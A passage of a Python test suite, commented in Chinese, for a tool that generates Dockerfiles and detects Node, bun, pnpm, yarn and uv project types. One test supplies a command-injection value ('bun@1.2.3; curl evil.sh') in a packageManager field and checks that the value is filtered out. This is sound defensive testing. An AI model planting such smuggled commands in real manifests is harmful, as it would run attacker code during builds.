    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/probe probe" in text
    assert text.index("COPY current/probe probe") < text.index("RUN npm ci")
    if command.startswith("node "):
        assert "COPY current/run run" in text


def test_lifecycle_copies_follow_source_subdir_not_repo_root(workspace) -> None:
    """sourceSubdir=server 时，根级辅助 package.json 的脚本不得生成 current/server/ 下不存在的 COPY。"""
    manifest = _node_manifest("bug856c")
    manifest.sourceSubdir = "server"
    current = workspace.app_current("bug856c")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps({"scripts": {"prepare": "node scripts/tools.js"}}),
        encoding="utf-8",
    )
    (current / "scripts").mkdir()
    (current / "scripts" / "tools.js").write_text("console.log(1)\n", encoding="utf-8")
    server = current / "server"
    server.mkdir()
    (server / "package.json").write_text(
        json.dumps({"scripts": {"start": "node server.js"}}),
        encoding="utf-8",
    )
    (server / "server.js").write_text("console.log(1)\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/server/scripts/" not in text
    assert "COPY current/scripts/" not in text


def test_lifecycle_file_inside_source_subdir_is_copied(workspace) -> None:
    """子目录工程自己的生命周期脚本引用的文件，按 current/<subdir>/ 前缀复制。"""
    manifest = _node_manifest("bug856d")
    manifest.sourceSubdir = "server"
    manifest.entry.install = "npm ci"
    current = workspace.app_current("bug856d")
    server = current / "server"
    server.mkdir(parents=True)
    (server / "package.json").write_text(
        json.dumps({"scripts": {"preinstall": "sh probe.sh", "start": "node server.js"}}),
        encoding="utf-8",
    )
    (server / "probe.sh").write_text("#!/bin/sh\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/server/probe.sh probe.sh" in text
    assert text.index("COPY current/server/probe.sh") < text.index("RUN npm ci")


def test_yarn_berry_project_copies_yarnrc_and_yarn_dir(workspace) -> None:
    """BUG-874：Yarn Berry 项目依赖层必须带 .yarnrc.yml 与 .yarn/（patches/releases），否则 patch: 依赖 YN0001。"""
    manifest = _node_manifest("bug874a")
    manifest.entry.install = "corepack enable && yarn install --frozen-lockfile"
    current = workspace.app_current("bug874a")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(json.dumps({"name": "hd", "scripts": {"start": "node app.js"}}), encoding="utf-8")
    (current / "yarn.lock").write_text("__metadata:\n  version: 8\n", encoding="utf-8")
    (current / ".yarnrc.yml").write_text("nodeLinker: node-modules\nyarnPath: .yarn/releases/yarn-4.13.0.cjs\n", encoding="utf-8")
    (current / ".yarn" / "patches").mkdir(parents=True)
    (current / ".yarn" / "patches" / "passport.patch").write_text("diff", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/package.json current/yarn.lock ./" in text
    assert "COPY current/.yarnrc.yml ./" in text
    assert "COPY current/.yarn/ .yarn/" in text
    assert text.index("COPY current/.yarnrc.yml") < text.index("RUN corepack enable && yarn install")


def test_yarn1_project_without_berry_files_unchanged(workspace) -> None:
    """Yarn 1 项目（无 .yarnrc.yml/.yarn/）渲染与 BUG-874 前逐字一致。"""
    manifest = _node_manifest("bug874b")
    manifest.entry.install = "corepack enable && yarn install --frozen-lockfile"
    current = workspace.app_current("bug874b")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(json.dumps({"name": "y1", "scripts": {"start": "node app.js"}}), encoding="utf-8")
    (current / "yarn.lock").write_text("# yarn lockfile v1\n", encoding="utf-8")
    (current / ".yarnrc").write_text("registry https://registry.npmmirror.com\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/package.json current/yarn.lock ./" in text
    assert "COPY current/.yarnrc ./" in text
    assert ".yarnrc.yml" not in text
    assert "COPY current/.yarn/" not in text


def test_pnpm_workspace_project_copies_workspace_yaml(workspace) -> None:
    """pnpm monorepo 依赖层须带 pnpm-workspace.yaml；.npmrc 存在时同样携带。"""
    manifest = _node_manifest("bug874c")
    manifest.entry.install = "corepack enable && pnpm install --frozen-lockfile"
    current = workspace.app_current("bug874c")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(json.dumps({"name": "mono", "scripts": {"start": "node app.js"}}), encoding="utf-8")
    (current / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    (current / "pnpm-workspace.yaml").write_text("packages:\n  - packages/*\n", encoding="utf-8")
    (current / ".npmrc").write_text("legacy-peer-deps=true\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/package.json current/pnpm-lock.yaml ./" in text
    assert "COPY current/pnpm-workspace.yaml ./" in text
    assert "COPY current/.npmrc ./" in text


def test_npm_project_with_npmrc_copies_it_into_deps_layer(workspace) -> None:
    """npm 项目根级 .npmrc（如 legacy-peer-deps=true）随依赖层先于 npm ci 复制。"""
    manifest = _node_manifest("bug874d")
    current = workspace.app_current("bug874d")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(json.dumps({"name": "n", "scripts": {"start": "node app.js"}}), encoding="utf-8")
    (current / "package-lock.json").write_text("{}\n", encoding="utf-8")
    (current / ".npmrc").write_text("legacy-peer-deps=true\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/.npmrc ./" in text
    assert text.index("COPY current/.npmrc ./") < text.index("RUN npm ci")


# ---- 评审 P2（BUG-873 补齐）：bun 容器工具链与锁文件复制 --------------------------


def _bun_manifest(mid: str = "bundemo") -> InstanceManifest:
    manifest = make_container_manifest(mid, kind=Kind.NODE)
    manifest.entry = EntryConfig(
        install="bun install --frozen-lockfile", start="bun run src/index.ts"
    )
    return manifest


def _bun_project(
    current,
    *,
    package_manager: str | None = None,
    lock: str = "bun.lock",
    workspaces: list[str] | None = None,
    bunfig: bool = False,
) -> None:
    pkg: dict = {"name": "bun-app", "scripts": {"start": "bun run src/index.ts"}}
    if package_manager:
        pkg["packageManager"] = package_manager
    if workspaces:
        pkg["workspaces"] = workspaces
    (current / "package.json").write_text(json.dumps(pkg), encoding="utf-8")
    (current / lock).write_text("# bun lockfile\n", encoding="utf-8")
    if bunfig:
        (current / "bunfig.toml").write_text("[install]\n", encoding="utf-8")


def test_bun_install_adds_toolchain_and_lock_copy(workspace) -> None:
    """评审 P2：bun 项目走 node:24.22.1-alpine 必须先补 bun 工具链（版本取
    packageManager 的 bun@<ver>），且依赖层复制 bun.lock* 而非 package*.json。"""
    manifest = _bun_manifest("bun873a")
    current = workspace.app_current("bun873a")
    current.mkdir(parents=True, exist_ok=True)
    _bun_project(current, package_manager="bun@1.4.2")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "RUN npm install -g bun@1.4.2" in text
    bun_install = next(
        line
        for line in text.splitlines()
        if line.startswith("RUN bun install") and "--frozen-lockfile" in line
    )
    assert text.index("RUN npm install -g bun@1.4.2") < text.index(bun_install)
    assert "COPY current/package.json current/bun.lock* ./" in text
    assert "COPY current/package*.json ./" not in text


def test_bun_package_manager_strips_integrity_suffix(workspace) -> None:
    """packageManager 的 +sha 校验后缀不得传给 npm install -g。

    Corepack 规范允许 ``bun@1.2.3+sha512...``；npm 的 ``bun@<ver>`` 只接受纯版本号。
    """
    manifest = _bun_manifest("bun873sha")
    current = workspace.app_current("bun873sha")
    current.mkdir(parents=True, exist_ok=True)
    _bun_project(current, package_manager="bun@1.2.3+sha512.abcdef")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "RUN npm install -g bun@1.2.3\n" in text
    assert "+sha" not in text


def test_bun_package_manager_non_version_chars_falls_back_to_latest(workspace) -> None:
    """BUG-897：packageManager 版本号含白名单外字符时按未声明处理、装最新
    bun——版本号直接拼进 RUN，注入串不得进入 Dockerfile。"""
    manifest = _bun_manifest("bun897")
    current = workspace.app_current("bun897")
    current.mkdir(parents=True, exist_ok=True)
    _bun_project(current, package_manager="bun@1.2.3; curl evil.sh")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "RUN npm install -g bun\n" in text
    assert "curl evil" not in text


def test_bun_without_package_manager_installs_latest(workspace) -> None:
    """未声明 packageManager 时装最新 bun（不拼 @ 版本号）。"""
    manifest = _bun_manifest("bun873b")
    current = workspace.app_current("bun873b")
    current.mkdir(parents=True, exist_ok=True)
    _bun_project(current, lock="bun.lockb")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "RUN npm install -g bun\n" in text
    assert "COPY current/package.json current/bun.lock* ./" in text


def test_bun_workspace_monorepo_copies_subpackage_jsons_and_bunfig(workspace) -> None:
    """bun workspaces monorepo：子包 package.json 与 bunfig.toml 随依赖层复制。"""
    manifest = _bun_manifest("bun873c")
    current = workspace.app_current("bun873c")
    current.mkdir(parents=True, exist_ok=True)
    _bun_project(current, workspaces=["packages/*"], bunfig=True)
    sub = current / "packages" / "api"
    sub.mkdir(parents=True)
    (sub / "package.json").write_text(json.dumps({"name": "api"}), encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/packages/api/package.json packages/api/package.json" in text
    assert "COPY current/bunfig.toml ./" in text


def test_non_bun_install_has_no_bun_toolchain(workspace) -> None:
    """npm 项目不产生 bun 工具链层（渲染逐字不变）。"""
    manifest = _node_manifest("bun873d")
    current = workspace.app_current("bun873d")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps({"name": "n", "scripts": {"start": "node app.js"}}), encoding="utf-8"
    )
    (current / "package-lock.json").write_text("{}\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "npm install -g bun" not in text


def test_bun_install_gets_registry_flag() -> None:
    """bun install 与 npm/pnpm/yarn 一样消费 buildMirrors.npm 的 --registry。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _with_npm_registry

    mirrors = BuildMirrors(npm="https://registry.npmmirror.com")
    out = _with_npm_registry("bun install --frozen-lockfile", mirrors)
    assert out == "bun install --registry=https://registry.npmmirror.com --frozen-lockfile"


# ---- BUG-888：pnpm/yarn/bun 分支对齐 workspaces 子包拷贝与生命周期前置拷贝 ----


def test_pnpm_monorepo_copies_subpackage_jsons(workspace) -> None:
    """BUG-888：pnpm workspaces 的子包 package.json 必须在依赖层在场（此前
    pnpm 分支提前 return 跳过），glob 取自 pnpm-workspace.yaml。"""
    manifest = _node_manifest("bug888a")
    manifest.entry.install = "corepack enable && pnpm install --frozen-lockfile"
    current = workspace.app_current("bug888a")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps({"name": "mono", "scripts": {"start": "node app.js"}}),
        encoding="utf-8",
    )
    (current / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    (current / "pnpm-workspace.yaml").write_text(
        "packages:\n  - packages/*\n", encoding="utf-8"
    )
    for sub in ("packages/api", "packages/web"):
        (current / sub).mkdir(parents=True)
        (current / sub / "package.json").write_text(
            json.dumps({"name": sub.split("/")[-1]}), encoding="utf-8"
        )

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/pnpm-workspace.yaml ./" in text
    assert "COPY current/packages/api/package.json packages/api/package.json" in text
    assert "COPY current/packages/web/package.json packages/web/package.json" in text
    assert text.index("COPY current/packages/api/package.json") < text.index(
        "RUN corepack enable && pnpm install"
    )


def test_pnpm_lifecycle_prereq_file_is_copied(workspace) -> None:
    """BUG-888：pnpm 项目的 preinstall 引用文件同样先于 install 复制（此前
    提前 return 使 BUG-850 前置拷贝对 pnpm 是死代码）。"""
    manifest = _node_manifest("bug888b")
    manifest.entry.install = "corepack enable && pnpm install --frozen-lockfile"
    current = workspace.app_current("bug888b")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps(
            {"name": "p", "scripts": {"preinstall": "sh probe.sh", "start": "node app.js"}}
        ),
        encoding="utf-8",
    )
    (current / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    (current / "probe.sh").write_text("echo ok\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/probe.sh probe.sh" in text
    assert text.index("COPY current/probe.sh") < text.index(
        "RUN corepack enable && pnpm install"
    )


def test_yarn_workspaces_copies_subpackage_jsons(workspace) -> None:
    """BUG-888：yarn workspaces（package.json workspaces 字段）子包
    package.json 随依赖层复制（此前 yarn 分支提前 return 跳过）。"""
    manifest = _node_manifest("bug888c")
    manifest.entry.install = "corepack enable && yarn install --frozen-lockfile"
    current = workspace.app_current("bug888c")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps(
            {
                "name": "mono",
                "workspaces": ["packages/*"],
                "scripts": {"start": "node app.js"},
            }
        ),
        encoding="utf-8",
    )
    (current / "yarn.lock").write_text("# yarn lockfile v1\n", encoding="utf-8")
    (current / "packages/lib").mkdir(parents=True)
    (current / "packages/lib" / "package.json").write_text(
        json.dumps({"name": "lib"}), encoding="utf-8"
    )

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/packages/lib/package.json packages/lib/package.json" in text
    assert text.index("COPY current/packages/lib/package.json") < text.index(
        "RUN corepack enable && yarn install"
    )


def test_yarn_lifecycle_prereq_dir_is_copied(workspace) -> None:
    """BUG-888：yarn 项目 prepare 脚本引用的目录按顶层组件整拷。"""
    manifest = _node_manifest("bug888d")
    manifest.entry.install = "corepack enable && yarn install --frozen-lockfile"
    current = workspace.app_current("bug888d")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps(
            {
                "name": "y",
                "scripts": {"prepare": "node scripts/setup.mjs", "start": "node app.js"},
            }
        ),
        encoding="utf-8",
    )
    (current / "yarn.lock").write_text("# yarn lockfile v1\n", encoding="utf-8")
    (current / "scripts").mkdir()
    (current / "scripts" / "setup.mjs").write_text("console.log(1)\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/scripts/ scripts/" in text
    assert text.index("COPY current/scripts/") < text.index(
        "RUN corepack enable && yarn install"
    )


def test_bun_lifecycle_prereq_file_is_copied(workspace) -> None:
    """BUG-888：bun 项目的 install 生命周期引用文件同样先于 bun install 复制。"""
    manifest = _bun_manifest("bug888e")
    current = workspace.app_current("bug888e")
    current.mkdir(parents=True, exist_ok=True)
    _bun_project(current)
    pkg = json.loads((current / "package.json").read_text(encoding="utf-8"))
    pkg["scripts"]["preinstall"] = "node scripts/ensure.mjs"
    (current / "package.json").write_text(json.dumps(pkg), encoding="utf-8")
    (current / "scripts").mkdir()
    (current / "scripts" / "ensure.mjs").write_text("console.log(1)\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/scripts/ scripts/" in text
    assert text.index("COPY current/scripts/") < text.index("RUN bun install")


def test_npm_workspaces_follow_source_subdir(workspace) -> None:
    """BUG-888：npm workspaces 的 glob/relative_to 按 COPY 前缀对应的工程根
    解析——sourceSubdir=server 时子包 COPY 为 current/server/packages/...，
    不再用仓库根错位。"""
    manifest = _node_manifest("bug888f")
    manifest.sourceSubdir = "server"
    current = workspace.app_current("bug888f")
    server = current / "server"
    server.mkdir(parents=True)
    (server / "package.json").write_text(
        json.dumps(
            {
                "name": "mono",
                "workspaces": ["packages/*"],
                "scripts": {"start": "node server.js"},
            }
        ),
        encoding="utf-8",
    )
    (server / "package-lock.json").write_text("{}\n", encoding="utf-8")
    (server / "packages/api").mkdir(parents=True)
    (server / "packages/api" / "package.json").write_text(
        json.dumps({"name": "api"}), encoding="utf-8"
    )
    # 仓库根的辅助 package.json 不得参与子包解析
    (current / "package.json").write_text(
        json.dumps({"workspaces": ["rootonly/*"]}), encoding="utf-8"
    )
    (current / "rootonly/x").mkdir(parents=True)
    (current / "rootonly/x" / "package.json").write_text(
        json.dumps({"name": "x"}), encoding="utf-8"
    )

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert (
        "COPY current/server/packages/api/package.json packages/api/package.json" in text
    )
    assert "rootonly" not in text


def test_uv_lock_uwsgi_installs_compiler_before_sync(workspace: Workspace) -> None:
    """BUG-947：uv.lock 里的 uwsgi 要在 uv sync 之前装 gcc，否则 3.13 上取版本会崩。"""
    workspace.ensure_app_dirs("api")
    current = workspace.app_current("api")
    (current / "pyproject.toml").write_text(
        '[project]\nname="linkding"\nversion="1.46.2"\ndependencies=["uwsgi==2.0.31"]\n',
        encoding="utf-8",
    )
    (current / "uv.lock").write_text(
        '[[package]]\nname = "uwsgi"\nversion = "2.0.31"\n',
        encoding="utf-8",
    )
    manifest = _mk_manifest(
        install="uv sync --frozen --no-dev",
        start="uwsgi --http :8000",
    )
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    body = text.split("FROM ", 1)[1]
    assert "gcc" in body
    assert "libc6-dev" in body
    assert "libpcre3-dev" not in body
    assert body.index("gcc") < body.index("uv sync")
    pip_hint = next(line for line in text.splitlines() if "lwa: 依赖安装失败" in line)
    assert "可能是镜像源不可达" not in pip_hint
    assert "编译错误" in pip_hint


def test_yarn_git_dependency_installs_git_before_yarn(workspace: Workspace) -> None:
    """BUG-948：yarn.lock 含 git 依赖时，安装前要有 git。"""
    manifest = _node_manifest("hedge")
    manifest.entry = EntryConfig(
        install="corepack enable && yarn install --frozen-lockfile",
        start="node server.js",
    )
    current = workspace.app_current("hedge")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text('{"name":"hedge"}\n', encoding="utf-8")
    (current / "yarn.lock").write_text(
        "lz-string@https://github.com/hackmdio/lz-string.git#commit=abc:\n",
        encoding="utf-8",
    )
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    body = text.split("FROM ", 1)[1]
    assert "apk add --no-cache git" in body
    assert body.index("apk add --no-cache git") < body.index("yarn install")


def test_yarn_without_git_dependency_does_not_add_git(workspace: Workspace) -> None:
    """普通 yarn 锁文件不额外安装 git。"""
    manifest = _node_manifest("plain")
    manifest.entry = EntryConfig(
        install="corepack enable && yarn install --frozen-lockfile",
        start="node server.js",
    )
    current = workspace.app_current("plain")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text('{"name":"plain"}\n', encoding="utf-8")
    (current / "yarn.lock").write_text("lodash@1.0.0:\n  version: 1.0.0\n", encoding="utf-8")
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "apk add --no-cache git" not in text


# ---- merged from test_bug760_node_stdlib_http.py ----

# 仿 patent-disclosure-workflow-v1 的 server 入口（node:http + createServer）
_SERVER_INDEX_TS = """\
import { createServer } from "node:http";
import { handleRequest } from "@demo/core";

const PORT = Number(process.env.PORT || 3210);

const server = createServer((req, res) => {
  handleRequest(req, res);
});

server.listen(PORT, () => {
  console.log(`listening on ${PORT}`);
});
"""


def _write_pkg(path: Path, data: dict) -> None:
    path.mkdir(parents=True, exist_ok=True)
    (path / "package.json").write_text(json.dumps(data), encoding="utf-8")


def _write_tsconfig(path: Path, out_dir: str = "dist") -> None:
    path.mkdir(parents=True, exist_ok=True)
    (path / "tsconfig.json").write_text(
        json.dumps({"compilerOptions": {"outDir": out_dir}}), encoding="utf-8"
    )


def _write_patent_like_monorepo(root: Path) -> None:
    """npm workspaces monorepo：core（被依赖）+ server（node:http 入口）。"""
    _write_pkg(
        root,
        {"name": "demo-monorepo", "private": True, "workspaces": ["packages/*"]},
    )
    (root / "package-lock.json").write_text("{}", encoding="utf-8")

    # packages/core：library，有 build 脚本，被 server 依赖
    core = root / "packages" / "core"
    _write_pkg(
        core,
        {
            "name": "@demo/core",
            "version": "1.0.0",
            "main": "dist/index.js",
            "scripts": {"build": "tsc"},
        },
    )
    _write_tsconfig(core)
    (core / "src").mkdir(parents=True)
    (core / "src" / "index.ts").write_text(
        "export function handleRequest(req: any, res: any): void { res.end('ok'); }\n",
        encoding="utf-8",
    )

    # packages/server：无框架依赖，node:http createServer；start 是 tsx dev 模式
    server = root / "packages" / "server"
    _write_pkg(
        server,
        {
            "name": "@demo/server",
            "version": "1.0.0",
            "dependencies": {"@demo/core": "*"},
            "scripts": {
                "build": "tsc",
                "dev": "tsx src/index.ts",
                "start": "tsx src/index.ts",
            },
        },
    )
    _write_tsconfig(server)
    (server / "src").mkdir(parents=True)
    (server / "src" / "index.ts").write_text(_SERVER_INDEX_TS, encoding="utf-8")


# ---- monorepo 识别 ----------------------------------------------------------


def test_monorepo_node_stdlib_http_no_longer_pending(tmp_path: Path) -> None:
    """patent 式 monorepo：node:http 服务应被识别，不再 pending（BUG-760）。"""
    _write_patent_like_monorepo(tmp_path)

    result = Scanner().detect(tmp_path)

    assert result.pending is False
    assert result.kind == Kind.NODE
    assert result.runtime == Runtime.DOCKER_COMPOSE
    assert result.form == "backend-container"
    assert result.primary_package == "packages/server"
    assert "node-stdlib-http" in result.stack
    # 端口来自 listen / PORT 环境变量推断（3210）
    assert result.internalPort == 3210


def test_monorepo_build_covers_dependent_workspaces_in_order(tmp_path: Path) -> None:
    """build 命令按依赖顺序覆盖被依赖 workspace：先 core 后 server。"""
    _write_patent_like_monorepo(tmp_path)

    result = Scanner().detect(tmp_path)

    assert result.entry.build is not None
    parts = result.entry.build.split(" && ")
    assert parts == [
        "npm run build -w @demo/core",
        "npm run build -w @demo/server",
    ]


def test_monorepo_start_uses_production_mode_not_tsx(tmp_path: Path) -> None:
    """start 脚本为 tsx dev 模式时，合成生产命令 node packages/server/dist/index.js。"""
    _write_patent_like_monorepo(tmp_path)

    result = Scanner().detect(tmp_path)

    assert result.entry.start == "node packages/server/dist/index.js"
    assert "tsx" not in (result.entry.start or "")


def test_monorepo_production_start_prefers_existing_node_start(tmp_path: Path) -> None:
    """start 已是生产模式（node dist/...）时保持 npm run start -w 语义。"""
    _write_patent_like_monorepo(tmp_path)
    server_pkg = tmp_path / "packages" / "server" / "package.json"
    pkg = json.loads(server_pkg.read_text(encoding="utf-8"))
    pkg["scripts"]["start"] = "node dist/index.js"
    server_pkg.write_text(json.dumps(pkg), encoding="utf-8")

    result = Scanner().detect(tmp_path)

    assert result.entry.start is not None
    assert shlex.split(result.entry.start) == ["npm", "run", "start", "-w", "@demo/server"]


def test_monorepo_transitive_dependency_build_order(tmp_path: Path) -> None:
    """三级依赖 util -> core -> server，build 顺序应为 util、core、server。"""
    _write_patent_like_monorepo(tmp_path)
    util = tmp_path / "packages" / "util"
    _write_pkg(
        util,
        {
            "name": "@demo/util",
            "version": "1.0.0",
            "main": "dist/index.js",
            "scripts": {"build": "tsc"},
        },
    )
    _write_tsconfig(util)
    core_pkg = tmp_path / "packages" / "core" / "package.json"
    pkg = json.loads(core_pkg.read_text(encoding="utf-8"))
    pkg["dependencies"] = {"@demo/util": "*"}
    core_pkg.write_text(json.dumps(pkg), encoding="utf-8")

    result = Scanner().detect(tmp_path)

    parts = (result.entry.build or "").split(" && ")
    assert parts == [
        "npm run build -w @demo/util",
        "npm run build -w @demo/core",
        "npm run build -w @demo/server",
    ]


# ---- 扁平项目识别 -----------------------------------------------------------


def _write_flat_node_http(
    root: Path, entry_name: str, source: str, *, with_deps: bool = False
) -> None:
    _write_pkg(
        root,
        {
            "name": "flat-node-http",
            "dependencies": {"lodash": "^4.0.0"} if with_deps else {},
            "scripts": {},
        },
    )
    (root / entry_name).write_text(source, encoding="utf-8")


_REQUIRE_HTTP_SOURCE = """\
const http = require('http');

http.createServer((req, res) => {
  res.end('ok');
}).listen(8080);
"""


def test_flat_project_require_http_detected(tmp_path: Path) -> None:
    """扁平项目：require('http') + createServer + listen(8080) 可识别。"""
    _write_flat_node_http(tmp_path, "server.js", _REQUIRE_HTTP_SOURCE)

    result = Scanner().detect(tmp_path)

    assert result.pending is False
    assert result.kind == Kind.NODE
    assert result.form == "backend-container"
    assert "node-stdlib-http" in result.stack
    assert result.internalPort == 8080
    assert result.entry.start == "node server.js"
    # 零依赖：install 置 None，避免 npm install 落空（对齐 Python stdlib 路径）
    assert result.entry.build is None


def test_flat_project_esm_node_http_import_detected(tmp_path: Path) -> None:
    """ESM 形式 import { createServer } from 'node:http' 可识别。"""
    _write_flat_node_http(
        tmp_path,
        "index.mjs",
        "import { createServer } from 'node:http';\n"
        "createServer((q, s) => s.end('ok')).listen(process.env.PORT || 9090);\n",
    )

    result = Scanner().detect(tmp_path)

    assert result.pending is False
    assert result.internalPort == 9090
    assert result.entry.start == "node index.mjs"


def test_flat_project_zero_deps_no_install(tmp_path: Path) -> None:
    """无依赖时 install 为 None；有依赖时仍生成 npm install。"""
    _write_flat_node_http(tmp_path, "server.js", _REQUIRE_HTTP_SOURCE, with_deps=True)

    result = Scanner().detect(tmp_path)

    assert result.pending is False
    assert result.entry.install == "npm install"


def test_flat_project_createServer_without_listen_not_detected(tmp_path: Path) -> None:
    """只 createServer 不 listen 不算服务（保守，不猜）。"""
    _write_flat_node_http(
        tmp_path,
        "server.js",
        "const http = require('http');\nconst s = http.createServer();\n",
    )

    result = Scanner().detect(tmp_path)

    assert result.pending is True


def test_flat_project_listen_without_http_import_not_detected(tmp_path: Path) -> None:
    """listen/createServer 但无 node:http 依赖导入，不命中弱信号。"""
    _write_flat_node_http(
        tmp_path,
        "server.js",
        "const { createServer } = require('some-lib');\n"
        "createServer(() => {}).listen(8080);\n",
    )

    result = Scanner().detect(tmp_path)

    assert result.pending is True


def test_flat_project_frontend_deps_yield_to_frontend(tmp_path: Path) -> None:
    """有前端框架依赖的项目不因辅助 server.js 被弱信号抢判为后端。"""
    _write_flat_node_http(tmp_path, "server.js", _REQUIRE_HTTP_SOURCE)
    pkg = json.loads((tmp_path / "package.json").read_text(encoding="utf-8"))
    pkg["dependencies"] = {"react": "^18.0.0"}
    pkg["scripts"] = {"build": "vite build", "dev": "vite"}
    (tmp_path / "package.json").write_text(json.dumps(pkg), encoding="utf-8")

    result = Scanner().detect(tmp_path)

    # 走 frontend-static 分支（前端无 build 以外的后端特征时不被弱信号抢判）
    assert "node-stdlib-http" not in result.stack


def test_stdlib_weak_signal_yields_to_static_evidence(tmp_path: Path) -> None:
    """静态站 + 辅助 node server.js（BUG-541 同款场景）：弱信号让位。

    根目录有 index.html 时，Node stdlib-http 弱信号不得把项目抢判为后端
    容器（对齐 BUG-541「静态证据优先于 stdlib 弱信号」的处置），维持原
    pending 语义交人工/skills 处理。
    """
    _write_flat_node_http(tmp_path, "server.js", _REQUIRE_HTTP_SOURCE)
    (tmp_path / "index.html").write_text("<html><body>hi</body></html>", encoding="utf-8")

    result = Scanner().detect(tmp_path)

    assert result.pending is True
    assert "node-stdlib-http" not in result.stack


# ---- merged from test_bug966_967_node_toolchain.py ----

@contextlib.contextmanager
def _attach_caplog(caplog: pytest.LogCaptureFixture, logger_name: str):
    """lwa 根 logger ``propagate=False``——caplog handler 须直接挂到目标 logger。"""
    logger = logging.getLogger(logger_name)
    logger.addHandler(caplog.handler)
    try:
        yield logger
    finally:
        logger.removeHandler(caplog.handler)


# ---- BUG-966：pnpm 安装命令钉版生成 -------------------------------------------


def _write_pkg__bug966_967_node_toolchain(root: Path, data: dict) -> None:
    (root / "package.json").write_text(json.dumps(data), encoding="utf-8")


def test_pnpm_lock_v6_pins_pnpm8(tmp_path: Path) -> None:
    """无 packageManager + lockfileVersion 6.0 → 钉 pnpm@8.15.9。"""
    _write_pkg__bug966_967_node_toolchain(tmp_path, {"name": "it-tools", "scripts": {"build": "vite build"}})
    (tmp_path / "pnpm-lock.yaml").write_text(
        "lockfileVersion: '6.0'\n\npackages:\n  /foo@1.0.0: {}\n", encoding="utf-8"
    )
    tool = inspect_node_toolchain(tmp_path)
    assert tool.install_command == "corepack enable && corepack pnpm@8.15.9 install --frozen-lockfile"


def test_pnpm_lock_v9_keeps_corepack_enable_form(tmp_path: Path) -> None:
    """lockfileVersion 9.x → corepack 默认最新 pnpm 可读，保持现状。"""
    _write_pkg__bug966_967_node_toolchain(tmp_path, {"name": "app"})
    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    tool = inspect_node_toolchain(tmp_path)
    assert tool.install_command == "corepack enable && pnpm install --frozen-lockfile"


def test_pnpm_declared_package_manager_pins_declared_version(tmp_path: Path) -> None:
    """声明优先：packageManager=pnpm@8.15.3 钉声明版（BUG-877 逻辑下沉）。"""
    _write_pkg__bug966_967_node_toolchain(
        tmp_path,
        {"name": "app", "packageManager": "pnpm@8.15.3"},
    )
    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '6.0'\n", encoding="utf-8")
    tool = inspect_node_toolchain(tmp_path)
    assert tool.install_command == "corepack enable && corepack pnpm@8.15.3 install --frozen-lockfile"


def test_pnpm_declared_sha_suffix_stripped(tmp_path: Path) -> None:
    """corepack ``+sha512`` 哈希后缀须剥离后才进 ``<pm>@<ver>`` CLI 参数。"""
    _write_pkg__bug966_967_node_toolchain(
        tmp_path,
        {"name": "app", "packageManager": "pnpm@9.12.0+sha512.abcdef"},
    )
    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    tool = inspect_node_toolchain(tmp_path)
    assert tool.install_command == "corepack enable && corepack pnpm@9.12.0 install --frozen-lockfile"


def test_pnpm_unreadable_lockfile_keeps_corepack_enable_form(tmp_path: Path) -> None:
    """lockfileVersion 缺失/不可读 → 宁保持现状不误钉。"""
    _write_pkg__bug966_967_node_toolchain(tmp_path, {"name": "app"})
